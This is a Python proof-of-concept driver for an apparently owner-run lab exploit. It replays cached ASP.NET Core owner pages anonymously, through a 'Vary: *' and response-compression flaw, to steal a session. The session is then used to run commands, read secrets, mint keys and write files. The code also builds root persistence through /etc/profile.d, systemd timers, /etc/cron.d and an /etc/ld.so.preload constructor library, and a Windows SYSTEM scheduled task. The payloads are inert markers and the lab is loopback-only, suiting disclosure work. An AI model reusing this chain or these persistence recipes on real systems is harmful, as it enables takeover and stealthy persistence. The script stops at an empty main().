#!/usr/bin/env python3
"""EOP-022 R3 synthetic/inert end-to-end driver.

Owner-only lab. No real Microsoft service, credential, customer data or production
system. All tokens, tenants, secrets, files and markers are synthetic/inert.
Loopback only.

The driver starts the stock ASP.NET Core lab app, runs the anonymous cache-replay
chain, and records exact check counts. On Linux it also runs a root-deployment phase,
a non-root deployment with a pre-existing root-delegating grant, and a no-compression
control. On Windows it runs the same chain plus admin/SYSTEM scheduled-task arms.
"""
from __future__ import annotations

import argparse
import gzip
import http.client
import json
import os
import platform
import re
import shlex
import shutil
import socketserver
import subprocess
import sys
import tempfile
import time
import urllib.parse
import uuid
from pathlib import Path

ROOT = Path(__file__).resolve().parent
IS_WIN = os.name == "nt"
IS_LINUX = sys.platform.startswith("linux")
IS_MAC = sys.platform == "darwin"
WORK = Path(os.environ.get("EOP_WORK", str(Path(tempfile.gettempdir()) / "eop022-r3")))
WORK.mkdir(parents=True, exist_ok=True)
try:
    os.chmod(WORK, 0o777)
except OSError:
    pass

DOTNET = os.environ.get("EOP_DOTNET") or shutil.which("dotnet") or "dotnet"


def randhex(n=8):
    return os.urandom(n).hex().upper()


class Rec:
    def __init__(self, name, rounds=0):
        self.name = name
        self.rounds = rounds
        self.checks = {}

    def ok(self, key, cond):
        self.checks.setdefault(key, [0, 0])[0 if cond else 1] += 1
        return bool(cond)

    def to_dict(self):
        total = sum(a + b for a, b in self.checks.values())
        failed = sum(b for a, b in self.checks.values())
        return {
            "rounds": self.rounds,
            "checks": self.checks,
            "total_checks": total,
            "failed": failed,
        }


def header_values(res, name):
    return [v for k, v in res["headers"] if k.lower() == name.lower()]


def header(res, name):
    vals = header_values(res, name)
    return vals[0] if vals else ""


def vary_tokens(res):
    out = []
    for v in header_values(res, "vary"):
        out += [t.strip() for t in v.split(",") if t.strip()]
    return out


def text(res):
    return res["body"].decode("utf-8", "replace")


class Client:
    def __init__(self, port, host="127.0.0.1"):
        self.port = port
        self.host = host

    def req(self, method, path, headers=None, body=None, timeout=40):
        conn = http.client.HTTPConnection(self.host, self.port, timeout=timeout)
        try:
            conn.request(method, path, body=body, headers=headers or {})
            r = conn.getresponse()
            raw = r.read()
            hs = r.getheaders()
            st = r.status
        finally:
            conn.close()
        enc = ""
        for k, v in hs:
            if k.lower() == "content-encoding":
                enc = v.lower()
        dec = gzip.decompress(raw) if enc == "gzip" and raw else raw
        return {
            "status": st,
            "headers": hs,
            "raw": raw,
            "body": dec,
            "content_encoding": enc,
        }

    def get(self, path, headers=None, timeout=40):
        return self.req("GET", path, headers=headers, timeout=timeout)

    def post(self, path, headers=None, body=b"", timeout=60):
        return self.req("POST", path, headers=headers, body=body, timeout=timeout)


def wait_health(port, logfile, seconds=60):
    deadline = time.time() + seconds
    c = Client(port)
    while time.time() < deadline:
        try:
            if c.get("/health", timeout=3)["status"] == 200:
                return True
        except Exception:
            pass
        time.sleep(0.3)
    tail = ""
    try:
        tail = Path(logfile).read_text(errors="replace")[-2000:]
    except Exception:
        pass
    raise RuntimeError(f"app on {port} did not become healthy; log tail:\n{tail}")


class App:
    def __init__(self, label, tfm, port, mode, data_dir, expected, root=False):
        self.label = label
        self.tfm = tfm
        self.port = port
        self.mode = mode
        self.data_dir = Path(data_dir)
        self.expected = expected
        self.root = root and IS_LINUX
        self.proc = None
        self.log = None
        self.pidfile = WORK / f"{label}.pid"
        self.logfile = WORK / f"{label}.log"

    def start(self):
        self.data_dir.mkdir(parents=True, exist_ok=True)
        try:
            os.chmod(self.data_dir, 0o777)
        except OSError:
            pass
        pub = ROOT / ("pub11" if self.tfm == "11" else "pub10")
        dll = pub / "R3App.dll"
        if not dll.exists():
            raise RuntimeError(f"missing app dll: {dll}")
        eop_env = dict(self.expected)
        eop_env["EOP_URL"] = f"http://127.0.0.1:{self.port}"
        eop_env["EOP_MODE"] = self.mode
        eop_env["EOP_DATA"] = str(self.data_dir)
        self.log = open(self.logfile, "ab")
        if self.root:
            if self.pidfile.exists():
                self.pidfile.unlink()
            assigns = " ".join(
                f"{k}={shlex.quote(str(v))}" for k, v in eop_env.items() if k.startswith("EOP_")
            )
            shell_cmd = (
                f"echo $$ > {shlex.quote(str(self.pidfile))}; "
                f"exec env {assigns} {shlex.quote(DOTNET)} {shlex.quote(str(dll))}"
            )
            self.proc = subprocess.Popen(
                ["sudo", "-n", "bash", "-c", shell_cmd],
                stdout=self.log,
                stderr=subprocess.STDOUT,
            )
        else:
            env = os.environ.copy()
            env.update(eop_env)
            self.proc = subprocess.Popen(
                [DOTNET, str(dll)],
                cwd=str(WORK),
                env=env,
                stdout=self.log,
                stderr=subprocess.STDOUT,
            )
        wait_health(self.port, self.logfile)
        return self

    def stop(self):
        try:
            if self.root:
                pid = None
                try:
                    pid = int(self.pidfile.read_text().strip())
                except Exception:
                    pass
                if pid:
                    subprocess.run(["sudo", "-n", "kill", "-TERM", str(pid)], capture_output=True)
                    time.sleep(0.3)
                    subprocess.run(["sudo", "-n", "kill", "-KILL", str(pid)], capture_output=True)
            if self.proc:
                try:
                    self.proc.wait(timeout=8)
                except Exception:
                    try:
                        self.proc.terminate()
                        self.proc.wait(timeout=5)
                    except Exception:
                        try:
                            self.proc.kill()
                        except Exception:
                            pass
        finally:
            if self.log:
                try:
                    self.log.close()
                except Exception:
                    pass
                self.log = None


class Downstream:
    def __init__(self, port, expected):
        self.port = port
        self.expected = expected
        self.proc = None
        self.log = None

    def start(self):
        env = os.environ.copy()
        env.update(
            {
                "EOP_DOWNSTREAM_PORT": str(self.port),
                "EOP_MASTER_KEY": self.expected["EOP_SERVICE_MASTER_KEY"],
                "EOP_SERVICE_SECRET": self.expected["EOP_SERVICE_SECRET"],
                "EOP_ALPHA_SECRET": self.expected["EOP_ALPHA_SECRET"],
                "EOP_BETA_SECRET": self.expected["EOP_BETA_SECRET"],
                "EOP_ACME_SECRET": self.expected["EOP_ACME_SECRET"],
                "EOP_BOOT": self.expected["EOP_BOOT"],
            }
        )
        self.log = open(WORK / f"downstream-{self.port}.log", "ab")
        self.proc = subprocess.Popen(
            [sys.executable, str(ROOT / "downstream.py")],
            env=env,
            stdout=self.log,
            stderr=subprocess.STDOUT,
        )
        c = Client(self.port)
        deadline = time.time() + 20
        while time.time() < deadline:
            try:
                r = c.get(
                    "/api/service/export",
                    {"X-Service-Token": self.expected["EOP_SERVICE_MASTER_KEY"]},
                    timeout=2,
                )
                if r["status"] == 200:
                    return self
            except Exception:
                pass
            time.sleep(0.2)
        raise RuntimeError("downstream did not start")

    def stop(self):
        if self.proc:
            try:
                self.proc.terminate()
                self.proc.wait(timeout=5)
            except Exception:
                try:
                    self.proc.kill()
                except Exception:
                    pass
        if self.log:
            self.log.close()


def make_expected():
    return {
        "EOP_BOOT": "BOOT-" + randhex(8),
        "EOP_OWNER_SECRET": "OWNER-SECRET-" + randhex(12),
        "EOP_ALPHA_SECRET": "ALPHA-SECRET-" + randhex(12),
        "EOP_BETA_SECRET": "BETA-SECRET-" + randhex(12),
        "EOP_ACME_SECRET": "ACME-SECRET-" + randhex(12),
        "EOP_SERVICE_MASTER_KEY": "SERVICE-MASTER-" + randhex(12),
        "EOP_SERVICE_SECRET": "SERVICE-SECRET-" + randhex(12),
        "EOP_LOGIN_KEY": "LOGINKEY-" + randhex(8),
    }


def expected_view(env):
    return {
        "boot": env["EOP_BOOT"],
        "owner_secret": env["EOP_OWNER_SECRET"],
        "alpha": env["EOP_ALPHA_SECRET"],
        "beta": env["EOP_BETA_SECRET"],
        "acme": env["EOP_ACME_SECRET"],
        "master_key": env["EOP_SERVICE_MASTER_KEY"],
        "service_secret": env["EOP_SERVICE_SECRET"],
        "login_key": env["EOP_LOGIN_KEY"],
        "probe_user": env.get("probe_user", "runner"),
    }


def login(client, login_key):
    r = client.get("/login?key=" + urllib.parse.quote(login_key))
    cookie = None
    for k, v in r["headers"]:
        if k.lower() == "set-cookie":
            cookie = v.split(";")[0]
            break
    return r, cookie


def parse_session(t):
    m = re.search(r"session=(\S+)", t)
    return m.group(1) if m else None


def parse_exec(t):
    m = re.search(r"exec=(\d+)", t)
    return m.group(1) if m else None


def owner_run(client, session, cmd):
    return client.post(
        "/owner/run?cmd=" + urllib.parse.quote(cmd),
        {"X-Owner-Session": session or ""},
        b"",
    )


def owner_write(client, session, path, content):
    return client.post(
        "/owner/files/write?path=" + urllib.parse.quote(path),
        {"X-Owner-Session": session or ""},
        content,
    )


def owner_read(client, session, path):
    return client.get(
        "/owner/files/read?path=" + urllib.parse.quote(path),
        {"X-Owner-Session": session or ""},
    )


def run_output(res):
    return text(res)


def core_rounds(client, login_key, exp, rounds, label, rec, ds=None):
    rec.rounds = rounds
    dsc = ds or client
    resp, cookie = login(client, login_key)
    rec.ok("login_200", resp["status"] == 200 and cookie is not None)
    last_session = None
    last_key = None
    sample = {}
    for i in range(rounds):
        path = f"/owner/dash/{label}-{i}-{randhex(4)}"
        prime = client.get(path, {"Cookie": cookie or "", "Accept-Encoding": "gzip"})
        pt = text(prime)
        sess = parse_session(pt)
        ex = parse_exec(pt)
        vt = vary_tokens(prime)
        rec.ok("prime_200", prime["status"] == 200)
        rec.ok("prime_cache_control_public", "public" in header(prime, "cache-control").lower())
        rec.ok("prime_vary_star_token", "*" in vt)
        rec.ok(
            "prime_vary_has_stock_appended_token",
            len(vt) > 1 and any(t.lower() != "*" for t in vt),
        )
        rec.ok("prime_vary_accept_encoding_token", any(t.lower() == "accept-encoding" for t in vt))

        att = client.get(path, {"Accept-Encoding": "gzip"})
        at = text(att)
        rec.ok("replay_200", att["status"] == 200)
        rec.ok("replay_same_body", att["body"] == prime["body"])
        rec.ok("replay_same_session", parse_session(at) == sess and sess is not None)
        rec.ok("replay_same_exec_counter", parse_exec(at) == ex and ex is not None)
        rec.ok("replay_age_header", header(att, "age") != "")

        wrong_ae = client.get(path, {})
        rec.ok("different_accept_encoding_401", wrong_ae["status"] == 401)

        unprimed = client.get(
            f"/owner/dash/{label}-unprimed-{i}-{randhex(4)}", {"Accept-Encoding": "gzip"}
        )
        rec.ok("unprimed_401", unprimed["status"] == 401)

        export_alpha_text = ""
        for tenant, key in (("alpha", exp["alpha"]), ("beta", exp["beta"]), ("acme", exp["acme"])):
            e = client.get(
                f"/owner/export?tenant={tenant}", {"X-Owner-Session": sess or ""}
            )
            rec.ok(f"export_{tenant}_200_secret", e["status"] == 200 and key in text(e))
            if tenant == "alpha":
                export_alpha_text = text(e)
        e = client.get("/owner/export?tenant=alpha", {})
        rec.ok("export_no_session_401", e["status"] == 401)
        e = client.get(
            "/owner/export?tenant=alpha", {"X-Owner-Session": "OWNERSESS-FORGED-" + randhex(4)}
        )
        rec.ok("export_forged_session_401", e["status"] == 401)

        sk = client.get("/owner/service-key", {"X-Owner-Session": sess or ""})
        rec.ok(
            "service_key_200_master_match",
            sk["status"] == 200 and exp["master_key"] in text(sk),
        )

        ds = dsc.get(
            "/api/service/export", {"X-Service-Token": exp["master_key"]}
        )
        rec.ok(
            "downstream_200_service_secret",
            ds["status"] == 200 and exp["service_secret"] in text(ds),
        )
        rec.ok(
            "downstream_200_tenant_secret",
            ds["status"] == 200 and exp["beta"] in text(ds) and "identity=svc-prod" in text(ds),
        )
        ds_no = dsc.get("/api/service/export", {})
        rec.ok("downstream_no_token_401", ds_no["status"] == 401)

        kc = client.post("/owner/keys", {"X-Owner-Session": sess or ""}, b"")
        km = re.search(r"API_KEY=(\S+)", text(kc))
        key = km.group(1) if km else None
        rec.ok("key_create_200", kc["status"] == 200 and key is not None)
        kr = client.get("/owner/secret?apikey=" + urllib.parse.quote(key or ""), {})
        rec.ok("minted_key_reads_owner_secret", kr["status"] == 200 and exp["owner_secret"] in text(kr))

        probe_cmd = "whoami" if IS_WIN else "id -u; id -un"
        rp = owner_run(client, sess, probe_cmd)
        rec.ok("owner_run_200", rp["status"] == 200)
        rec.ok("owner_run_200_exit0", rp["status"] == 200 and "CMD_EXIT=0" in text(rp))
        rec.ok("owner_run_identity", exp["probe_user"].lower() in text(rp).lower())

        fpath = str(WORK / f"write-{label}-{i}-{randhex(4)}.txt")
        content = ("SYNTHETIC-FILE-" + randhex(8)).encode()
        fw = owner_write(client, sess, fpath, content)
        rec.ok("file_write_200", fw["status"] == 200)
        fr = owner_read(client, sess, fpath)
        rec.ok("file_read_match", fr["status"] == 200 and fr["body"] == content)
        unauth_cmd = "whoami" if IS_WIN else "id -u"
        rec.ok("run_no_session_401", owner_run(client, None, unauth_cmd)["status"] == 401)
        rec.ok(
            "files_no_session_401",
            client.post(
                "/owner/files/write?path=" + urllib.parse.quote(str(WORK / "unauth.txt")), {}, b"x"
            )["status"]
            == 401,
        )

        last_session = sess
        last_key = key
        if not sample:
            sample = {
                "prime_vary_tokens": vt,
                "prime_content_encoding": prime["content_encoding"],
                "prime_cache_control": header(prime, "cache-control"),
                "replay_age": header(att, "age"),
                "replay_status": att["status"],
                "replay_body_matches_prime": att["body"] == prime["body"],
                "session": sess,
                "owner_run_stdout": run_output(rp)[:400],
                "dashboard_head": pt[:240],
                "export_alpha": export_alpha_text,
                "downstream": text(ds)[:240],
            }
    return last_session, last_key, sample


def control_rounds(client, login_key, exp, rounds, label, rec):
    """Same app without stock ResponseCompression: exact Vary: * is enforced."""
    rec.rounds = rounds
    resp, cookie = login(client, login_key)
    rec.ok("login_200", resp["status"] == 200 and cookie is not None)
    for i in range(rounds):
        path = f"/owner/dash/{label}-{i}-{randhex(4)}"
        prime = client.get(path, {"Cookie": cookie or "", "Accept-Encoding": "gzip"})
        vt = vary_tokens(prime)
        rec.ok("no_compression_prime_200", prime["status"] == 200)
        rec.ok("no_compression_vary_exact_star", vt == ["*"])
        att = client.get(path, {"Accept-Encoding": "gzip"})
        rec.ok("no_compression_replay_401", att["status"] == 401)
        att2 = client.get(path, {})
        rec.ok("no_compression_replay_no_ae_401", att2["status"] == 401)

        plain_path = f"/owner/plain/{label}-{i}-{randhex(4)}"
        pp = client.get(plain_path, {"Cookie": cookie or "", "Accept-Encoding": "gzip"})
        rec.ok("plain_vary_prime_200", pp["status"] == 200)
        pa = client.get(plain_path, {"Accept-Encoding": "gzip"})
        rec.ok(
            "plain_vary_still_caches",
            pa["status"] == 200 and pa["body"] == pp["body"] and header(pa, "age") != "",
        )
    return {"sample_vary_tokens": vt}


def cors_control(client, login_key, rounds, label, rec):
    """Stock CORS (two origins) adds Vary: Origin at OnStarting, after the cache decision."""
    rec.rounds = rounds
    origin = "https://owner.example.test"
    resp, cookie = login(client, login_key)
    rec.ok("login_200", resp["status"] == 200 and cookie is not None)
    for i in range(rounds):
        path = f"/owner/dash/{label}-{i}-{randhex(4)}"
        prime = client.get(path, {"Cookie": cookie or "", "Origin": origin})
        vt = vary_tokens(prime)
        rec.ok("cors_prime_200", prime["status"] == 200)
        rec.ok("cors_vary_star_token", "*" in vt)
        rec.ok("cors_vary_origin_token", "Origin" in vt)
        att = client.get(path, {"Origin": origin})
        rec.ok("cors_replay_401", att["status"] == 401)
    return {"sample_vary_tokens": vt}


def root_extras(client, session, exp, rec, preload_bytes, marker):
    rec.rounds = 1
    samples = {}
    rec.ok("root_ready_session", session is not None)
    r = owner_run(client, session, "id -u; id -un")
    samples["identity"] = text(r)[:500]
    rec.ok("root_owner_run_uid0_root", "CMD_EXIT=0" in text(r) and "STDOUT=0\nroot" in text(r))
    rec.ok("root_identity_is_root", "root" in text(r))

    rootonly = "/root/eop022-r3-rootonly.txt"
    rr = owner_read(client, session, rootonly)
    rec.ok("root_only_file_read_200", rr["status"] == 200 and marker in rr["body"].decode("utf-8", "replace"))
    rn = owner_read(client, None, rootonly)
    rec.ok("root_only_file_no_session_401", rn["status"] == 401)

    rootwrite = "/root/eop022-r3-written.txt"
    wbody = ("ROOT-WRITTEN-" + randhex(8)).encode()
    rw = owner_write(client, session, rootwrite, wbody)
    rec.ok("root_file_write_200", rw["status"] == 200)
    rstat = owner_run(client, session, f"stat -c '%u:%a' {rootwrite}")
    rec.ok("root_file_owner_uid0", "STDOUT=0:" in text(rstat))
    rrd = owner_read(client, session, rootwrite)
    rec.ok("root_written_readback", rrd["status"] == 200 and rrd["body"] == wbody)

    # /etc/profile.d login-shell persistence (5 cycles).
    profile = "/etc/profile.d/eop022-r3.sh"
    for i in range(5):
        owner_run(client, session, f"rm -f {profile} /tmp/eop022-r3-profile-marker")
        ctl = owner_run(
            client,
            session,
            "rm -f /tmp/eop022-r3-profile-marker; bash -l -c 'true'; test -f /tmp/eop022-r3-profile-marker && echo PROFILE_PRESENT || echo PROFILE_ABSENT",
        )
        rec.ok("profile_absence_control", "PROFILE_ABSENT" in text(ctl))
        hook = "printf 'PROFILE_OK uid=%s\\n' \"$(id -u)\" >> /tmp/eop022-r3-profile-marker\n"
        hw = owner_write(client, session, profile, hook.encode())
        rec.ok("profile_hook_write_200", hw["status"] == 200)
        trig = owner_run(client, session, "bash -l -c 'true'; cat /tmp/eop022-r3-profile-marker")
        samples.setdefault("profile", text(trig)[:500])
        rec.ok("profile_hook_exec_uid0", "PROFILE_OK uid=0" in text(trig))
        owner_run(client, session, f"rm -f {profile} /tmp/eop022-r3-profile-marker")
    owner_run(client, session, f"rm -f {profile} /tmp/eop022-r3-profile-marker")

    # systemd timer/service: enabled + executed now. Availability is recorded, not assumed.
    avail = owner_run(
        client,
        session,
        "for i in 1 2 3 4 5 6 7 8 9 10; do s=$(systemctl is-system-running 2>&1); echo STATE=$s; case \"$s\" in running|degraded) break;; esac; sleep 3; done; command -v systemctl || true",
    )
    systemd_running = "STATE=running" in text(avail) or "STATE=degraded" in text(avail)
    rec.ok("systemd_available", systemd_running)
    if systemd_running:
        unit = (
            "[Unit]\nDescription=EOP-022 R3 inert synthetic persistence proof\n\n"
            "[Service]\nType=oneshot\n"
            "ExecStart=/bin/sh -c 'id -u > /tmp/eop022-r3-systemd-marker; echo SYSTEMD_OK >> /tmp/eop022-r3-systemd-marker'\n"
        )
        timer = (
            "[Unit]\nDescription=EOP-022 R3 inert timer\n\n"
            "[Timer]\nOnActiveSec=2s\nAccuracySec=1s\nUnit=eop022-r3.service\n\n"
            "[Install]\nWantedBy=timers.target\n"
        )
        for i in range(3):
            owner_run(
                client,
                session,
                "systemctl disable --now eop022-r3.timer >/dev/null 2>&1 || true; "
                "rm -f /etc/systemd/system/eop022-r3.service /etc/systemd/system/eop022-r3.timer "
                "/tmp/eop022-r3-systemd-marker; systemctl daemon-reload >/dev/null 2>&1 || true",
            )
            w1 = owner_write(client, session, "/etc/systemd/system/eop022-r3.service", unit.encode())
            w2 = owner_write(client, session, "/etc/systemd/system/eop022-r3.timer", timer.encode())
            rec.ok("systemd_units_written", w1["status"] == 200 and w2["status"] == 200)
            en = owner_run(
                client,
                session,
                "systemctl daemon-reload && systemctl enable --now eop022-r3.timer && "
                "sleep 3; cat /tmp/eop022-r3-systemd-marker 2>/dev/null; "
                "systemctl is-enabled eop022-r3.timer",
            )
            samples.setdefault("systemd", text(en)[:800])
            rec.ok("systemd_timer_executed_uid0", "SYSTEMD_OK" in text(en) and "STDOUT=0" in text(en))
            rec.ok("systemd_timer_enabled", "enabled" in text(en))
        owner_run(
            client,
            session,
            "systemctl disable --now eop022-r3.timer >/dev/null 2>&1 || true; "
            "rm -f /etc/systemd/system/eop022-r3.service /etc/systemd/system/eop022-r3.timer "
            "/tmp/eop022-r3-systemd-marker; systemctl daemon-reload >/dev/null 2>&1 || true",
        )

    # cron: write /etc/cron.d and wait for a root cron execution.
    cron_state = owner_run(
        client, session, "pgrep -x cron >/dev/null || pgrep -x crond >/dev/null; echo CRON_RC=$?"
    )
    samples["cron_state"] = text(cron_state)[:500]
    cron_running = "CRON_RC=0" in text(cron_state)
    rec.ok("cron_daemon_running_before", cron_running)
    started_cron = False
    if not cron_running:
        svc = owner_run(client, session, "service cron start >/dev/null 2>&1 || true; sleep 2; pgrep -x cron >/dev/null || pgrep -x crond >/dev/null; echo CRON_RC=$?")
        if "CRON_RC=0" in text(svc):
            cron_running = True
            started_cron = True
            rec.ok("cron_daemon_started_by_root", True)
    if cron_running:
        cronfile = (
            "* * * * * root /bin/sh -c 'id -u > /tmp/eop022-r3-cron-marker; echo CRON_OK >> /tmp/eop022-r3-cron-marker'\n"
        )
        cw = owner_write(client, session, "/etc/cron.d/eop022-r3", cronfile.encode())
        rec.ok("cron_file_written", cw["status"] == 200)
        owner_run(client, session, "rm -f /tmp/eop022-r3-cron-marker")
        deadline = time.time() + 80
        got = ""
        while time.time() < deadline:
            rd = owner_read(client, session, "/tmp/eop022-r3-cron-marker")
            if rd["status"] == 200:
                got = rd["body"].decode("utf-8", "replace")
                if "CRON_OK" in got:
                    break
            time.sleep(2)
        samples["cron_marker"] = got[:500]
        rec.ok("cron_executed_uid0", "CRON_OK" in got and got.startswith("0"))
        owner_run(
            client,
            session,
            "rm -f /etc/cron.d/eop022-r3 /tmp/eop022-r3-cron-marker"
            + ("; service cron stop >/dev/null 2>&1 || true" if started_cron else ""),
        )
    else:
        rec.ok("cron_executed_uid0", False)

    # /etc/ld.so.preload: host-wide code injection into every dynamically linked process.
    ctl = owner_run(
        client,
        session,
        "rm -f /tmp/eop022-r3-preload-marker; /bin/true; test -f /tmp/eop022-r3-preload-marker && echo PRELOAD_PRESENT || echo PRELOAD_ABSENT",
    )
    rec.ok("preload_absence_control", "PRELOAD_ABSENT" in text(ctl))
    for i in range(3):
        owner_run(
            client,
            session,
            "rm -f /etc/ld.so.preload /tmp/eop022-r3-preload-marker",
        )
        wso = owner_write(client, session, "/tmp/eop022-r3-preload.so", preload_bytes)
        wpl = owner_write(client, session, "/etc/ld.so.preload", b"/tmp/eop022-r3-preload.so\n")
        rec.ok("preload_files_written", wso["status"] == 200 and wpl["status"] == 200)
        trig = owner_run(
            client,
            session,
            "/bin/true; sleep 0.3; cat /tmp/eop022-r3-preload-marker 2>/dev/null",
        )
        samples.setdefault("preload_trigger", text(trig)[:500])
        rec.ok("preload_constructor_uid0", "uid=0" in text(trig))
        cleanup = owner_run(
            client,
            session,
            "rm -f /etc/ld.so.preload /tmp/eop022-r3-preload.so /tmp/eop022-r3-preload-marker",
        )
        rec.ok("preload_cleanup_rc0", "CMD_EXIT=0" in text(cleanup))
        gone = owner_run(
            client, session, "test -e /etc/ld.so.preload && echo EXISTS || echo ABSENT"
        )
        rec.ok("preload_removed", "STDOUT=ABSENT" in text(gone))
    owner_run(client, session, "rm -f /etc/ld.so.preload /tmp/eop022-r3-preload.so /tmp/eop022-r3-preload-marker")
    return samples


def nonroot_grant(client, session, rec):
    rec.rounds = 1
    r = owner_run(client, session, "id -u; id -un")
    rec.ok("nonroot_owner_run_uid_not0", "CMD_EXIT=0" in text(r) and "STDOUT=0\n" not in text(r))
    s = owner_run(client, session, "sudo -n id -u; sudo -n id -un")
    rec.ok("nonroot_sudo_nopasswd_root", "CMD_EXIT=0" in text(s) and "STDOUT=0\nroot" in text(s))
    marker = "SUDO-ROOT-" + randhex(8)
    w = owner_run(
        client,
        session,
        f"sudo -n sh -c 'printf \"{marker}\\n\" > /root/eop022-r3-sudo-root.txt; cat /root/eop022-r3-sudo-root.txt'",
    )
    rec.ok("nonroot_sudo_writes_root_file", "CMD_EXIT=0" in text(w) and marker in text(w))
    rd = owner_run(client, session, "cat /root/eop022-r3-sudo-root.txt 2>&1")
    rec.ok("root_file_unreadable_without_grant", marker not in text(rd))
    owner_run(client, session, "sudo -n rm -f /root/eop022-r3-sudo-root.txt")


def restart_cycles(tfm, root, cycles, rec, prefix):
    rec.rounds = cycles
    for i in range(cycles):
        data = WORK / f"data-{prefix}-{i}"
        sess = None
        key = None
        e1 = make_expected()
        e1["probe_user"] = "root" if (root and IS_LINUX) else os.environ.get("EOP_EXPECT_USER", "runner")
        port = 6127
        app1 = App(f"{prefix}-a{i}", tfm, port, "compression", data, e1, root=root).start()
        try:
            c = Client(port)
            _, cookie = login(c, e1["EOP_LOGIN_KEY"])
            path = f"/owner/dash/{prefix}-{i}-{randhex(4)}"
            prime = c.get(path, {"Cookie": cookie or "", "Accept-Encoding": "gzip"})
            att = c.get(path, {"Accept-Encoding": "gzip"})
            sess = parse_session(text(att))
            rec.ok("restart_pre_replay_200", att["status"] == 200 and sess is not None and att["body"] == prime["body"])
            kc = c.post("/owner/keys", {"X-Owner-Session": sess or ""}, b"")
            km = re.search(r"API_KEY=(\S+)", text(kc))
            key = km.group(1) if km else None
            rec.ok("restart_key_minted", kc["status"] == 200 and key is not None)
            kr = c.get("/owner/secret?apikey=" + urllib.parse.quote(key or ""), {})
            rec.ok("restart_pre_key_reads_old_secret", kr["status"] == 200 and e1["EOP_OWNER_SECRET"] in text(kr))
        finally:
            app1.stop()
        e2 = make_expected()
        e2["EOP_LOGIN_KEY"] = e1["EOP_LOGIN_KEY"]
        e2["probe_user"] = e1["probe_user"]
        app2 = App(f"{prefix}-b{i}", tfm, port, "compression", data, e2, root=root).start()
        try:
            c2 = Client(port)
            old = c2.get("/owner/export?tenant=alpha", {"X-Owner-Session": sess or ""})
            rec.ok("restart_old_session_401", old["status"] == 401)
            kr2 = c2.get("/owner/secret?apikey=" + urllib.parse.quote(key or ""), {})
            rec.ok(
                "restart_persisted_key_reads_new_secret",
                kr2["status"] == 200
                and e2["EOP_OWNER_SECRET"] in text(kr2)
                and e1["EOP_OWNER_SECRET"] not in text(kr2),
            )
            rec.ok("restart_new_boot", e2["EOP_BOOT"] != e1["EOP_BOOT"])
        finally:
            app2.stop()


def windows_extras(client, session, rec):
    rec.rounds = 1
    samples = {}
    rec.ok("win_ready_session", session is not None)
    r = owner_run(client, session, r"C:\Windows\System32\whoami.exe")
    rec.ok("win_owner_run_200", r["status"] == 200 and "CMD_EXIT=0" in text(r))
    who = text(r)
    samples["whoami"] = who[:500]
    rec.ok("win_identity_runneradmin", "runneradmin" in who.lower())
    groups = owner_run(client, session, r"C:\Windows\System32\whoami.exe /groups")
    samples["groups"] = text(groups)[:1800]
    high = "S-1-16-12288" in text(groups) or "High Mandatory Level" in text(groups)
    rec.ok("win_high_integrity", high)
    admin = "S-1-5-32-544" in text(groups) or "BUILTIN\\Administrators" in text(groups)
    rec.ok("win_administrators_group", admin)

    wfile = r"C:\Windows\System32\eop022-r3-admin.txt"
    content = ("ADMIN-WRITE-" + randhex(8)).encode()
    w = owner_write(client, session, wfile, content)
    rec.ok("win_system32_write_200", w["status"] == 200)
    rd = owner_read(client, session, wfile)
    rec.ok("win_system32_readback", rd["status"] == 200 and rd["body"] == content)
    rec.ok("win_system32_no_session_401", owner_read(client, None, wfile)["status"] == 401)

    task_cmd_path = r"C:\ProgramData\eop022-r3-task.cmd"
    system_out = r"C:\Windows\System32\eop022-r3-system.txt"
    batch = (
        "@echo off\r\n"
        f"C:\\Windows\\System32\\whoami.exe > {system_out}\r\n"
        f"C:\\Windows\\System32\\whoami.exe /groups >> {system_out}\r\n"
        "echo SYSTEM_TASK_OK >> " + system_out + "\r\n"
    )
    wb = owner_write(client, session, task_cmd_path, batch.encode())
    rec.ok("win_task_cmd_written", wb["status"] == 200)
    owner_run(client, session, f"del /q {system_out} 2>nul")
    create = owner_run(
        client,
        session,
        f'schtasks /Create /TN EOP022R3SYSTEM /TR "cmd.exe /c {task_cmd_path}" /SC ONSTART /RU SYSTEM /RL HIGHEST /F',
    )
    samples["schtasks_create"] = text(create)[:1000]
    rec.ok("win_system_task_created", create["status"] == 200 and "CMD_EXIT=0" in text(create))
    run = owner_run(client, session, "schtasks /Run /TN EOP022R3SYSTEM")
    rec.ok("win_system_task_run", run["status"] == 200 and "CMD_EXIT=0" in text(run))
    got = ""
    deadline = time.time() + 30
    while time.time() < deadline:
        rr = owner_read(client, session, system_out)
        if rr["status"] == 200:
            got = rr["body"].decode("utf-8", "replace")
            if "SYSTEM_TASK_OK" in got:
                break
        time.sleep(1)
    samples["system_out"] = got[:1500]
    rec.ok("win_system_task_executed_as_system", "nt authority\\system" in got.lower() and "SYSTEM_TASK_OK" in got)
    q = owner_run(
        client,
        session,
        "schtasks /Query /TN EOP022R3SYSTEM /V /FO LIST | findstr /I \"Run As User Run Level Task To Run Schedule Type Status\"",
    )
    samples["task_query"] = text(q)[:1000]
    rec.ok("win_system_task_registered_persistent", "SYSTEM" in text(q).upper())
    owner_run(client, session, "schtasks /Delete /TN EOP022R3SYSTEM /F")
    owner_run(client, session, f"del /q {task_cmd_path} {system_out} {wfile} 2>nul")
    rec.ok("win_task_cleanup", "CMD_EXIT=0" in text(owner_run(client, session, "schtasks /Query /TN EOP022R3SYSTEM 2>nul || echo TASK_GONE")))
    return samples


def compile_preload():
    src = r'''
#define _GNU_SOURCE
#include <fcntl.h>
#include <unistd.h>
#include <stdio.h>
__attribute__((constructor)) static void eop022_r3_init(void) {
    int fd = open("/tmp/eop022-r3-preload-marker", O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd >= 0) {
        char buf[64];
        int n = snprintf(buf, sizeof buf, "uid=%d\n", (int)geteuid());
        if (n > 0) { ssize_t w = write(fd, buf, (size_t)n); (void)w; }
        close(fd);
    }
}
'''
    srcp = WORK / "eop022-r3-preload.c"
    so = WORK / "eop022-r3-preload.so"
    srcp.write_text(src)
    subprocess.run(["gcc", "-shared", "-fPIC", "-O2", "-o", str(so), str(srcp)], check=True)
    return so.read_bytes()


def platform_label():
    try:
        user = os.environ.get("EOP_EXPECT_USER") or (
            "runner" if IS_LINUX else (os.environ.get("USER") or platform.node())
        )
    except Exception:
        user = "user"
    return {
        "system": platform.system(),
        "release": platform.release(),
        "machine": platform.machine(),
        "python": sys.version.split()[0],
        "uid": os.getuid() if hasattr(os, "getuid") else None,
        "user": user,
        "dotnet": subprocess.run([DOTNET, "--version"], capture_output=True, text=True).stdout.strip(),
    }


def main():
